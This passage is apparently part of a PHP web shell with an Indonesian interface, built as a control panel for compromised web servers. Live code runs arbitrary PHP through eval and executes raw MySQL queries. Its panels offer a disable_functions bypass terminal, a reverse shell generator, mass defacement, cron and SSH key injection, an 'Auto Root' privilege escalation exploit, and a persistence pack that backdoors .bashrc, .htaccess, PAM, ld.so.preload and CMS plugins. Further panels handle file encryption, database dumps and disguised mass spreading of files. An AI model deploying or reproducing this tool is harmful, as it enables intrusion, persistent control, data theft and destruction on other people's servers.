                <button type="submit" name="fm_create" value="1" class="btn">+ Buat</button>
            </form>
            <form method="POST" style="display:inline">
                <input type="hidden" name="fm_dir" value="<?= fm_html($fmDir) ?>">
                <input type="text" name="fm_zip_src" placeholder="src" style="width:180px">
                <input type="text" name="fm_zip_dest" placeholder="dest" style="width:180px">
                <button type="submit" name="fm_zip" value="1" class="btn btn-pack">📦 Zip</button>
            </form>
            <form method="POST" style="display:inline">
                <input type="hidden" name="fm_dir" value="<?= fm_html($fmDir) ?>">
                <input type="text" name="fm_unzip_src" placeholder="zip" style="width:180px">
                <input type="text" name="fm_unzip_dest" placeholder="dest" style="width:180px">
                <button type="submit" name="fm_unzip" value="1" class="btn btn-pack">📂 Unzip</button>
            </form>
        </div>
        <?php if (!empty($fmList)): ?>
        <table class="tool-table">
            <tr><th>Nama</th><th>Type</th><th>Size</th><th>Perm</th><th>Aksi</th></tr>
            <?php foreach ($fmList as $f): $fp = rtrim($fmDir, '/') . '/' . $f['file']; $isDir = ($f['type'] === 'dir'); ?>
            <tr>
                <td><form method="POST" style="display:inline"><input type="hidden" name="fm_dir" value="<?= fm_html($fp) ?>"><button type="submit" name="fm_list" value="1" style="background:none;border:none;color:#00bfff;text-decoration:underline;cursor:pointer;font:16px monospace;padding:0"><?= $isDir?'📁':'📄' ?> <?= fm_html($f['file']) ?></button></form></td>
                <td><?= fm_html($f['type']) ?></td>
                <td><?= $isDir?'--':round($f['size']/1024,2).' KB' ?></td>
                <td><code><?= fm_html($f['perm']) ?></code></td>
                <td>
                    <form method="POST" style="display:inline" onsubmit="return confirm('Hapus?')"><input type="hidden" name="fm_dir" value="<?= fm_html($fmDir) ?>"><input type="hidden" name="fm_del_path" value="<?= fm_html($fp) ?>"><button type="submit" name="fm_delete" value="1" class="btn btn-danger">🗑️</button></form>
                    <?php if (!$isDir): ?><form method="POST" style="display:inline"><input type="hidden" name="fm_dir" value="<?= fm_html($fmDir) ?>"><input type="hidden" name="fm_edit_path" value="<?= fm_html($fp) ?>"><button type="submit" class="btn">✏️</button></form><?php endif; ?>
                </td>
            </tr>
            <?php endforeach; ?>
        </table>
        <?php endif; ?>
        <?php if ($fmEditContent !== null): ?>
        <div style="margin-top:15px;padding:10px;border:1px solid #333;border-radius:4px;background:#0a0a0a">
            <b style="color:#00bfff">Edit: <?= fm_html($_POST['fm_edit_path']) ?></b>
            <form method="POST" style="margin-top:8px">
                <input type="hidden" name="fm_dir" value="<?= fm_html($fmDir) ?>">
                <input type="hidden" name="fm_edit_path" value="<?= fm_html($_POST['fm_edit_path']) ?>">
                <textarea name="fm_content" style="height:400px;font-size:13px"><?= fm_html($fmEditContent) ?></textarea>
                <button type="submit" name="fm_save" value="1" class="btn">💾 Simpan</button>
            </form>
        </div>
        <?php endif; ?>
    </div>

    <!-- SYSTEM -->
    <div class="tab-pane" id="tab-sys">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🖥️ System Info</div><div class="acc-body">
            <table class="tool-table">
                <tr><th>OS</th><td><?= fm_html(php_uname()) ?></td></tr>
                <tr><th>IP Public</th><td><?= fm_html(@file_get_contents('https://api.ipify.org') ?: 'Unknown') ?></td></tr>
                <tr><th>PHP</th><td><?= phpversion() ?></td></tr>
                <tr><th>disable_functions</th><td style="color:#ff4444;word-break:break-all"><?= fm_html(ini_get('disable_functions') ?: 'None') ?></td></tr>
            </table>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">💻 Terminal (Bypass disable_functions)</div><div class="acc-body">
            <p style="color:#aaa;font-size:12px;margin-bottom:8px">Auto-coba: shell_exec → exec → system → passthru → proc_open → popen → CGI → LD_PRELOAD → FFI → mail → imagick → imap</p>
            <form style="display:flex;gap:10px;margin-bottom:10px" onsubmit="return tbRun(event)">
                <input type="text" id="tb_cmd" placeholder="whoami / ls -la / id" style="flex:1" required>
                <button type="submit" class="btn btn-pack">▶ Execute</button>
            </form>
            <div id="tb_result"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🐘 PHP Executor</div><div class="acc-body">
            <form method="POST"><textarea name="php_code" placeholder="echo 'Hello';" style="height:100px;color:#00bfff" required></textarea><button type="submit" name="php_eval" value="1" class="btn">Run PHP</button></form>
            <?php if (isset($_POST['php_eval'])): 
                register_shutdown_function(function() {
                    $e = error_get_last();
                    if ($e && $e['type'] === E_PARSE) {
                        echo '<div style="color:#ff4444;padding:10px;background:#111;border:1px solid #ff4444;margin-top:10px">Parse error: ' . fm_html($e['message']) . ' line ' . $e['line'] . '</div>';
                    }
                });
                ob_start(); 
                try { eval($_POST['php_code']); } catch (Throwable $ex) { echo 'Exception: ' . $ex->getMessage(); } 
                $evalOut = ob_get_clean(); 
            ?>
            <div style="margin-top:10px;padding:10px;background:#111;border:1px solid #333;color:#ccc"><b>Output:</b><br><pre style="white-space:pre-wrap"><?= fm_html($evalOut) ?></pre></div>
            <?php endif; ?>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">⚡ Mass Chmod</div><div class="acc-body">
            <form method="POST" style="display:flex;gap:10px;flex-wrap:wrap">
                <input type="text" name="mass_dir" value="<?= fm_html($abs) ?>" style="width:300px">
                <select name="mass_mode"><option value="0755">0755</option><option value="0644">0644</option><option value="0777">0777</option></select>
                <button type="submit" name="mass_chmod" value="1" class="btn btn-danger" onclick="return confirm('Yakin?')">Apply</button>
            </form>
            <?php if (isset($_POST['mass_chmod']) && !empty($_POST['mass_dir'])) {
                $dir = $_POST['mass_dir']; $mode = octdec($_POST['mass_mode']); $count = 0;
                if (is_dir($dir)) {
                    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir));
                    foreach ($it as $file) { if (chmod($file->getPathname(), $file->isDir() ? 0755 : $mode)) $count++; }
                    echo '<div style="color:#00bfff;margin-top:10px">✅ ' . $count . ' file/folder.</div>';
                } else echo '<div style="color:#ff4444;margin-top:10px">❌ Tidak ditemukan.</div>';
            } ?>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🗄️ MySQL Runner</div><div class="acc-body">
            <form method="POST">
                <input type="text" name="db_host" value="localhost" style="width:100px">
                <input type="text" name="db_user" placeholder="User" required>
                <input type="password" name="db_pass" placeholder="Pass">
                <input type="text" name="db_name" placeholder="DB" required><br><br>
                <textarea name="db_query" placeholder="SELECT * FROM users LIMIT 5;" style="height:100px" required></textarea><br>
                <button type="submit" name="db_exec" value="1" class="btn">Execute</button>
            </form>
            <?php if (isset($_POST['db_exec'])) {
                $mysqli = @new mysqli($_POST['db_host'], $_POST['db_user'], $_POST['db_pass'], $_POST['db_name']);
                if ($mysqli->connect_errno) echo '<div style="color:#ff4444;margin-top:10px">❌ ' . $mysqli->connect_error . '</div>';
                else {
                    $res = $mysqli->query($_POST['db_query']);
                    if ($res === false) echo '<div style="color:#ff4444;margin-top:10px">❌ ' . $mysqli->error . '</div>';
                    elseif ($res === true) echo '<div style="color:#00bfff;margin-top:10px">✅ OK</div>';
                    else {
                        echo '<div style="margin-top:10px;overflow:auto"><table class="tool-table"><tr>';
                        while ($field = $res->fetch_field()) echo '<th>' . fm_html($field->name) . '</th>';
                        echo '</tr>';
                        while ($row = $res->fetch_assoc()) { echo '<tr>'; foreach ($row as $v) echo '<td>' . fm_html(substr($v, 0, 50)) . '</td>'; echo '</tr>'; }
                        echo '</table></div>';
                    }
                }
            } ?>
        </div></div>
    </div>

    <!-- EXTRAS -->
    <div class="tab-pane" id="tab-extras">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔍 File Search</div><div class="acc-body">
            <div style="display:flex;gap:6px;flex-wrap:wrap">
                <input type="text" id="fs_dir" value="<?= fm_html($abs) ?>" style="width:250px">
                <input type="text" id="fs_pat" placeholder="nama" style="width:150px">
                <input type="text" id="fs_content" placeholder="isi" style="width:150px">
                <button class="btn" onclick="doFileSearch()">🔍</button>
            </div>
            <div id="fs_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">✏️ Bulk Replace</div><div class="acc-body">
            <div style="display:flex;gap:6px;flex-wrap:wrap">
                <input type="text" id="br_dir" value="<?= fm_html($abs) ?>" style="width:250px">
                <input type="text" id="br_search" placeholder="cari" style="width:150px">
                <input type="text" id="br_replace" placeholder="ganti" style="width:150px">
                <input type="text" id="br_ext" placeholder="ext" style="width:60px">
                <button class="btn btn-danger" onclick="doBulkReplace()">🔁</button>
            </div>
            <div id="br_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔌 Port Scanner</div><div class="acc-body">
            <div style="display:flex;gap:6px;flex-wrap:wrap">
                <input type="text" id="ps_host" value="127.0.0.1" style="width:200px">
                <input type="text" id="ps_ports" value="21,22,25,80,443,3306,8080,8443,2082,2083,2086,2087" style="width:350px">
                <button class="btn" onclick="doPortScan()">🔍</button>
            </div>
            <div id="ps_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">💀 Reverse Shell</div><div class="acc-body">
            <div style="display:flex;gap:6px;flex-wrap:wrap">
                <input type="text" id="rs_ip" placeholder="IP" value="<?= fm_html($_SERVER['HTTP_HOST'] ?? '127.0.0.1') ?>" style="width:200px">
                <input type="number" id="rs_port" value="4444" style="width:100px">
                <select id="rs_type"><option value="php">PHP</option><option value="bash">Bash</option><option value="nc">NC</option><option value="python">Python</option><option value="perl">Perl</option></select>
                <button class="btn btn-danger" onclick="genRevShell()">⚡</button>
            </div>
            <div id="rs_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">💥 Mass Deface</div><div class="acc-body">
            <input type="text" id="md_dir" value="<?= fm_html($abs) ?>" style="width:280px">
            <input type="text" id="md_filename" value="index.php" style="width:120px"><br>
            <textarea id="md_html" placeholder="<h1>pwned</h1>" style="height:80px"></textarea>
            <button class="btn btn-danger" onclick="doMassDeface()">💥 Deface</button>
            <div id="md_result" style="margin-top:10px"></div>
        </div></div>
    </div>

    <!-- DEPLOY -->
    <div class="tab-pane" id="tab-deploy">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔵 WP Plugin/Theme</div><div class="acc-body">
            <input type="text" id="depWpPath" value="<?= fm_html($abs) ?>" style="width:280px">
            <select id="depWpType"><option value="plugins">plugins</option><option value="themes">themes</option></select>
            <input type="file" id="depWpZip" accept=".zip">
            <button class="btn btn-pack" onclick="deployWpZip()">🚀 Deploy</button>
            <div id="depWpResult" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🟠 Joomla Template</div><div class="acc-body">
            <input type="text" id="depJPath" value="<?= fm_html($abs) ?>" style="width:280px">
            <input type="file" id="depJZip" accept=".zip">
            <button class="btn btn-pack" onclick="deployJoomlaZip()">🚀 Deploy</button>
            <div id="depJResult" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">💾 cPanel Backup</div><div class="acc-body">
            <button class="btn btn-pack" onclick="doCpanelBackup()">💾 Backup</button>
            <div id="depBackupResult" style="margin-top:10px"></div>
        </div></div>
    </div>

    <!-- CRYPTO -->
    <div class="tab-pane" id="tab-crypto">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔐 Encrypt/Decrypt</div><div class="acc-body">
            <div style="display:flex;gap:6px;flex-wrap:wrap">
                <input type="text" id="cr_path" placeholder="/path/file" style="width:300px">
                <input type="text" id="cr_key" placeholder="key" style="width:150px">
                <select id="cr_mode"><option value="encrypt">Encrypt</option><option value="decrypt">Decrypt</option></select>
                <button class="btn btn-danger" onclick="doCrypto()">🔐</button>
            </div>
            <div id="cr_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🗄️ MySQL Dump</div><div class="acc-body">
            <div style="display:flex;gap:6px;flex-wrap:wrap">
                <input type="text" id="dd_host" value="localhost" style="width:100px">
                <input type="text" id="dd_user" placeholder="User" style="width:120px">
                <input type="password" id="dd_pass" placeholder="Pass" style="width:120px">
                <input type="text" id="dd_name" placeholder="DB" style="width:150px">
                <input type="text" id="dd_out" value="/tmp/dump.sql" style="width:200px">
                <button class="btn" onclick="doDbDump()">💾</button>
            </div>
            <div id="dd_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔑 SSH Key</div><div class="acc-body">
            <input type="text" id="sk_key" placeholder="ssh-rsa AAAA..." style="width:400px">
            <button class="btn btn-pack" onclick="doSshKey()">🔑 Deploy</button>
            <div id="sk_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">⏰ Cron Inject</div><div class="acc-body">
            <input type="text" id="ci_line" placeholder="* * * * * curl ..." style="width:400px">
            <button class="btn btn-danger" onclick="doCronInject()">⏰</button>
            <div id="ci_result" style="margin-top:10px"></div>
        </div></div>
    </div>

    <!-- MASS CMS -->
    <div class="tab-pane" id="tab-mass">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🎯 Auto Grab Semua CMS (per user)</div><div class="acc-body">
            <p style="color:#aaa;font-size:12px;margin-bottom:8px">Scan semua domain + admin detail, group per user.</p>
            <button class="btn btn-pack" onclick="doAutoGrabCms()">🎯 Auto Grab Sekarang</button>
            <div id="agc_result" style="margin-top:15px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🌐 Grab All Domains</div><div class="acc-body">
            <button class="btn btn-pack" onclick="doGrabDomains()">🌐 Grab Semua Domain</button>
            <div id="gd_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔍 Scan CMS</div><div class="acc-body">
            <div style="display:flex;gap:8px;flex-wrap:wrap">
                <input type="text" id="mass_root" value="/home" style="width:250px">
                <input type="number" id="mass_depth" value="6" style="width:60px">
                <button class="btn" onclick="doMassScan()">🔍 Scan</button>
                <button class="btn btn-pack" onclick="doMassCreateAll()">🚀 Mass Create Semua</button>
            </div>
            <div id="mass_result" style="margin-top:10px"></div>
        </div></div>
    </div>

    <!-- PRIVESC -->
    <div class="tab-pane" id="tab-privesc">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔓 Auto Privesc Checker</div><div class="acc-body">
            <button class="btn btn-pack" onclick="runPrivesc()">🔍 Scan Semua Vektor</button>
            <div id="privesc_result" style="margin-top:10px"></div>
        </div></div>
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">💀 Auto Root</div><div class="acc-body">
            <p style="color:#ffcc00;font-size:12px">⚠️ Auto-exploit — bisa crash service.</p>
            <button class="btn btn-danger" onclick="runAutoRoot()">💀 AUTO ROOT</button>
            <div id="autoroot_result" style="margin-top:10px"></div>
        </div></div>
    </div>

    <!-- PERSISTENCE -->
    <div class="tab-pane" id="tab-persist">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔒 Persistence Pack</div><div class="acc-body">
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">Callback URL (kosong = Telegram):</label><br>
                <input type="text" id="persist_callback" placeholder="https://..." style="width:100%;margin-top:4px">
            </div>
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">SSH Public Key (kosong = auto-generate):</label><br>
                <input type="text" id="persist_sshkey" placeholder="ssh-ed25519 AAAA..." style="width:100%;margin-top:4px">
            </div>
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">Pilih mekanisme:</label>
                <div style="display:grid;grid-template-columns:1fr 1fr;gap:4px;margin-top:6px;font-size:13px">
                    <label><input type="checkbox" class="pm" value="cron" checked> ⏰ Cron</label>
                    <label><input type="checkbox" class="pm" value="sshkey" checked> 🔑 SSH Key</label>
                    <label><input type="checkbox" class="pm" value="wp_plugin" checked> 🔵 WP Plugin</label>
                    <label><input type="checkbox" class="pm" value="wp_muplugin" checked> 🔵 WP Mu-Plugin</label>
                    <label><input type="checkbox" class="pm" value="joomla_template" checked> 🟠 Joomla Template</label>
                    <label><input type="checkbox" class="pm" value="bashrc" checked> 💻 .bashrc</label>
                    <label><input type="checkbox" class="pm" value="htaccess" checked> 🌐 .htaccess</label>
                    <label><input type="checkbox" class="pm" value="userini" checked> 🐘 .user.ini</label>
                    <label><input type="checkbox" class="pm" value="systemd"> ⚙️ Systemd (root)</label>
                    <label><input type="checkbox" class="pm" value="forward"> 📧 .forward</label>
                    <label><input type="checkbox" class="pm" value="ldpreload"> 💉 ld.so.preload (root)</label>
                    <label><input type="checkbox" class="pm" value="pam"> 🔐 PAM (root)</label>
                </div>
            </div>
            <div style="margin-bottom:10px;padding:8px;background:#0a0a0a;border:1px dashed #333;border-radius:4px">
                <label style="color:#aaa;font-size:12px">Custom respawn path (kosong = auto):</label><br>
                <input type="text" id="respawn_path" placeholder="/var/tmp/.system-cache-helper.sh" style="width:100%;margin-top:4px;font-size:12px">
            </div>
            <button class="btn btn-danger" onclick="runPersistence('selected')">💀 Install Selected</button>
            <button class="btn btn-danger" onclick="runPersistence('all')">💀 Install ALL</button>
            <button class="btn" onclick="runPersistenceRemove()">🧹 Remove ALL</button>
            <button class="btn btn-danger" onclick="runRespawn()">🔄 Install Auto-Respawn</button>
            <button class="btn" onclick="runRespawnRemove()">🛑 Remove Respawn</button>
            <div id="persist_result" style="margin-top:15px"></div>
        </div></div>
    </div>

    <!-- MASS TEBAR -->
    <div class="tab-pane" id="tab-tebar">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">📡 Mass Tebar File</div><div class="acc-body">
            <div style="margin-bottom:10px;padding:10px;background:#0a0a0a;border:1px dashed #333;border-radius:4px">
                <label style="color:#aaa;font-size:13px">File sumber:</label><br>
                <input type="file" id="tebar_file" style="margin-top:4px">
                <div style="color:#666;font-size:12px;margin-top:4px">Atau tempel konten:</div>
                <textarea id="tebar_content" placeholder="<script>alert(1)</script>" style="height:80px;font-size:12px;margin-top:4px"></textarea>
            </div>
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">Mode penyamaran:</label>
                <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:6px">
                    <label style="flex:1;min-width:150px;padding:10px;background:#111;border:2px solid #222;border-radius:6px;cursor:pointer;font-size:12px">
                        <input type="radio" name="tebar_mode" value="asli" checked> <b style="color:#00bfff">📄 Nama Asli</b>
                    </label>
                    <label style="flex:1;min-width:150px;padding:10px;background:#111;border:2px solid #222;border-radius:6px;cursor:pointer;font-size:12px">
                        <input type="radio" name="tebar_mode" value="samar_sama"> <b style="color:#00bfff">🔒 Samar Sama</b>
                    </label>
                    <label style="flex:1;min-width:150px;padding:10px;background:#111;border:2px solid #222;border-radius:6px;cursor:pointer;font-size:12px">
                        <input type="radio" name="tebar_mode" value="samar_beda"> <b style="color:#00bfff">🎲 Samar Beda</b>
                    </label>
                </div>
            </div>
            <button class="btn btn-pack" onclick="tebarPreview()">🔍 Preview Target</button>
            <button class="btn btn-danger" onclick="tebarExec()">🚀 TEBAR</button>
            <div id="tebar_result" style="margin-top:15px"></div>
        </div></div>
    </div>

    <!-- HTACCESS -->
    <div class="tab-pane" id="tab-htaccess">
        <div class="acc-item"><div class="acc-head" onclick="toggleAcc(this)">🔧 Mass HTACCESS</div><div class="acc-body">
            <div style="margin-bottom:10px;padding:8px;background:#0f1a0f;border:1px solid #00bfff;border-radius:4px;font-size:12px;color:#00bfff">
                🛡️ <b>Auto-protect aktif:</b> file <code><?= fm_html(basename(__FILE__)) ?></code> akan otomatis di-allow.
            </div>
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">Preset aturan:</label>
                <div id="ht_presets" style="display:grid;grid-template-columns:1fr 1fr;gap:6px;margin-top:6px"></div>
            </div>
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">Konten .htaccess:</label>
                <textarea id="ht_content" style="height:150px;font-size:12px;color:#00bfff"></textarea>
                <div id="ht_hint" style="color:#ffcc00;font-size:11px;margin-top:4px"></div>
            </div>
            <div style="margin-bottom:10px">
                <label style="color:#aaa;font-size:13px">Mode tulis:</label>
                <select id="ht_mode">
                    <option value="append">Append</option>
                    <option value="prepend">Prepend</option>
                    <option value="replace">Replace</option>
                </select>
            </div>
            <button class="btn btn-pack" onclick="htPreview()">🔍 Preview Target</button>
            <button class="btn btn-danger" onclick="htExec()">🔧 TEBAR HTACCESS</button>
            <div id="ht_result" style="margin-top:15px"></div>
        </div></div>
    </div>
</div>

<!-- MAIN FILE MANAGER -->
<?php if ($e !== '') { if (!$ek) { ?>
<p>File not found. <a href="<?php echo $self ?>">back</a></p>
<?php } elseif (@filesize(fm_full($e)) > 16777216) { ?>
<p>File too large.</p>
<?php } else { $ec = fm_read(fm_full($e), false); if ($ec === false) { ?>
<p>Cannot read file.</p>
<?php } elseif (!@preg_match('//u', $ec) || strpos($ec, "\0") !== false) { ?>
<p>Binary or non-UTF-8.</p>
<?php } else { ?>
<form method="<?php echo $gm ? 'get' : 'post' ?>" action="<?php echo $self ?>">
<?php echo fm_field('a', 's') . fm_field('p', fm_hex($e)) . ($gm ? fm_field('g', '1') : '') ?>
<p><?php echo fm_html($e) ?> &nbsp; <a href="<?php echo $self ?>?d=<?php echo fm_hex(fm_up($e)) . $mq ?>">back</a></p>
<textarea name="c"><?php echo fm_html($ec) ?></textarea>
<p><button type="submit">Save</button></p>
</form>
<?php } } } elseif ($n !== '') { if (!$nk) { ?>
<p>File not found. <a href="<?php echo $self ?>">back</a></p>
<?php } else { ?>
<form method="<?php echo $gm ? 'get' : 'post' ?>" action="<?php echo $self ?>">
<?php echo fm_field('a', 'r') . fm_field('p', fm_hex($n)) . fm_field('d', fm_hex($cur)) . ($gm ? fm_field('g', '1') : '') ?>
<p>New name: <input type="text" name="n" value="<?php echo fm_html(basename($n)) ?>"> <button type="submit">Rename</button> &nbsp; <a href="<?php echo $self ?>?d=<?php echo fm_hex($cur) . $mq ?>">back</a></p>
</form>
<?php } } elseif ($c !== '') { if (!$ck) { ?>
<p>File not found. <a href="<?php echo $self ?>">back</a></p>
<?php } else { ?>
<form method="<?php echo $gm ? 'get' : 'post' ?>" action="<?php echo $self ?>">
<?php echo fm_field('a', 'c') . fm_field('p', fm_hex($c)) . fm_field('d', fm_hex($cur)) . ($gm ? fm_field('g', '1') : '') ?>
<p>Mode: <input type="text" name="o" value="<?php echo fm_html(function_exists('fileperms') ? decoct(@fileperms(fm_full($c)) & 07777) : '') ?>" size="4"> <button type="submit">Chmod</button> &nbsp; <a href="<?php echo $self ?>?d=<?php echo fm_hex($cur) . $mq ?>">back</a></p>
</form>
<?php } } else { ?>
<div class="bar">
<form method="post" enctype="multipart/form-data" action="<?php echo $self ?>">
<?php echo fm_field('a', 'u') . fm_field('p', fm_hex($cur)) . fm_field('d', fm_hex($cur)) . ($gm ? fm_field('g', '1') : '') ?>
<input type="file" name="f"> <button type="submit">Upload</button>
</form>
<form method="<?php echo $gm ? 'get' : 'post' ?>" action="<?php echo $self ?>">
<?php echo fm_field('p', fm_hex($cur)) . fm_field('d', fm_hex($cur)) . ($gm ? fm_field('g', '1') : '') ?>
<input type="text" name="n" size="8" placeholder="name"> <button type="submit" name="a" value="m">New Dir</button> <button type="submit" name="a" value="t">New File</button>
</form>
</div>
<table>
<tr><th>Name</th><th>Size</th><th>Perms</th><th>Modified</th><th>Action</th></tr>
<?php if ($cur !== '/') { ?><tr><td colspan="5"><a href="<?php echo $self ?>?d=<?php echo fm_hex(fm_up($cur)) . $qq ?>">..</a></td></tr><?php } ?>
<?php foreach (array($D, $F) as $k => $L) foreach ($L as $f) { $r = rtrim($cur, '/') . '/' . $f; $t = function_exists('filemtime') ? @filemtime($abs . '/' . $f) : 0; $s = function_exists('filesize') ? @filesize($abs . '/' . $f) : false; ?>
<tr data-o="<?php echo $self . ($k ? '?e=' : '?d=') . fm_hex($r) . $qq ?>" data-n="<?php echo $self . '?r=' . fm_hex($r) . '&amp;d=' . fm_hex($cur) . $qq ?>" data-c="<?php echo $self . '?c=' . fm_hex($r) . '&amp;d=' . fm_hex($cur) . $qq ?>" data-d="<?php echo $self . '?a=d&amp;p=' . fm_hex($r) . '&amp;d=' . fm_hex($cur) . $qq ?>"<?php if ($k) { ?> data-x="<?php echo $self . '?a=x&amp;p=' . fm_hex($r) ?>"<?php } ?>>
<td><a href="<?php echo $self . ($k ? '?e=' : '?d=') . fm_hex($r) . $qq ?>"><?php echo fm_html($f) ?><?php echo $k ? '' : '/' ?></a></td>
<td class="r"><?php echo $k ? ($s === false ? '-' : fm_bytes($s)) : '-' ?></td>
<td><?php echo fm_mode($abs . '/' . $f) ?></td>
<td><?php echo fm_time($t) ?></td>
<td>
<?php if ($k) { ?><a href="<?php echo $self ?>?e=<?php echo fm_hex($r) . $qq ?>">edit</a> <?php } ?>
<a href="<?php echo $self ?>?r=<?php echo fm_hex($r) ?>&amp;d=<?php echo fm_hex($cur) . $qq ?>">rename</a>
<a href="<?php echo $self ?>?c=<?php echo fm_hex($r) ?>&amp;d=<?php echo fm_hex($cur) . $qq ?>">chmod</a>
<?php if ($gm) { ?><a href="<?php echo $self ?>?a=d&amp;p=<?php echo fm_hex($r) ?>&amp;d=<?php echo fm_hex($cur) . $qq ?>" onclick="return confirm('Delete?')">delete</a>
<?php } else { ?>
<form method="post" action="<?php echo $self ?>" class="inline" onsubmit="return confirm('Delete?')">
<?php echo fm_field('a', 'd') . fm_field('p', fm_hex($r)) . fm_field('d', fm_hex($cur)) ?><button type="submit">delete</button>
</form>
<?php } ?>
</td>
</tr>
<?php } ?>
</table>
<?php } ?>

<script>
/* CONTEXT MENU */
var fmM=null;
document.oncontextmenu=function(e){
    var t=e.target;while(t&&t.tagName!='TR')t=t.parentNode;
    if(!t||!t.getAttribute('data-d'))return true;
    e.preventDefault();
    var m=document.createElement('div');m.className='menu';
    var a=[['Open',t.getAttribute('data-o')],['Rename',t.getAttribute('data-n')],['Chmod',t.getAttribute('data-c')]];
    if(t.getAttribute('data-x'))a.push(['Download',t.getAttribute('data-x')]);
    a.push(['Delete',t.getAttribute('data-d')]);
    for(var i=0;i<a.length;i++){var b=document.createElement('a');b.href=a[i][1];b.textContent=a[i][0];if(a[i][0]=='Delete')b.onclick=function(){return confirm('Delete?')};m.appendChild(b)}
    if(fmM)fmM.parentNode.removeChild(fmM);fmM=m;document.body.appendChild(m);
    m.style.left=Math.min(e.clientX,innerWidth-140)+'px';m.style.top=Math.min(e.clientY,innerHeight-160)+'px';
    return false;
};
document.onclick=function(){if(fmM){fmM.parentNode.removeChild(fmM);fmM=null}};

function toggleTools(){var p=document.getElementById('toolsPanel'),b=document.getElementById('toolsToggle');if(p.classList.contains('open')){p.classList.remove('open');b.innerHTML='🛠️ Open Tools';localStorage.setItem('toolsPanelOpen','false')}else{p.classList.add('open');b.innerHTML='❌ Close Tools';localStorage.setItem('toolsPanelOpen','true')}}
function switchTab(evt,tabId){document.querySelectorAll('.tab-btn').forEach(b=>b.classList.remove('active'));document.querySelectorAll('.tab-pane').forEach(p=>p.classList.remove('active'));evt.currentTarget.classList.add('active');var pane=document.getElementById('tab-'+tabId);if(pane)pane.classList.add('active');localStorage.setItem('activeToolsTab',tabId)}
function toggleAcc(el){var item=el.parentElement;var idx=Array.from(document.querySelectorAll('.acc-item')).indexOf(item);if(item.classList.contains('open')){item.classList.remove('open');localStorage.setItem('accState_'+idx,'closed')}else{item.classList.add('open');localStorage.setItem('accState_'+idx,'open')}}
function usePath(id){document.getElementById(id).value="<?= fm_html($abs) ?>";}

function fmJsonReq(url,data,cb){
    var xhr=new XMLHttpRequest();xhr.open('POST',url,true);xhr.setRequestHeader('X-Requested-With','XMLHttpRequest');
    xhr.onreadystatechange=function(){
        if(xhr.readyState===4){
            var text=xhr.responseText;
            var r;
            try{r=JSON.parse(text)}
            catch(e){
                var jsonMatch=text.match(/\{[\s\S]*\}$/);
                if(jsonMatch){try{r=JSON.parse(jsonMatch[0])}catch(e2){r={ok:false,err:'parse_error',raw:text.substr(0,500)}}}
                else{r={ok:false,err:'parse_error',raw:text.substr(0,500)}}
            }
            cb(r);
        }
    };
    var fd=new FormData();for(var k in data){if(Array.isArray(data[k])){for(var i=0;i<data[k].length;i++)fd.append(k+'[]',data[k][i])}else{fd.append(k,data[k])}}
    xhr.send(fd);
}

document.addEventListener('DOMContentLoaded',function(){
    if(localStorage.getItem('toolsPanelOpen')==='true'){document.getElementById('toolsPanel').classList.add('open');document.getElementById('toolsToggle').innerHTML='❌ Close Tools'}
    var activeTab=localStorage.getItem('activeToolsTab')||'wp';
    document.querySelectorAll('.tab-btn').forEach(function(b){if(b.getAttribute('onclick')&&b.getAttribute('onclick').includes("'"+activeTab+"'"))b.classList.add('active');else b.classList.remove('active')});
    document.querySelectorAll('.tab-pane').forEach(function(p){p.classList.remove('active')});
    var ap=document.getElementById('tab-'+activeTab);if(ap)ap.classList.add('active');
    document.querySelectorAll('.acc-item').forEach(function(item,index){if(localStorage.getItem('accState_'+index)==='open')item.classList.add('open')});
    if(document.getElementById('jumperSelect'))loadJumpTargets();
    if(document.getElementById('ht_presets'))htLoadPresets();
});

/* JUMPER */
function loadJumpTargets(){
    var sel=document.getElementById('jumperSelect');if(!sel)return;
    sel.innerHTML='<option value="">loading...</option>';
    fmJsonReq('?ajax=1',{jump_targets:'1'},function(r){
        if(!r.ok){sel.innerHTML='<option value="">error</option>';return}
        sel.innerHTML='<option value="">-- domain --</option>';
        var curRoot="<?= fm_html($abs) ?>";
        r.targets.forEach(function(t){
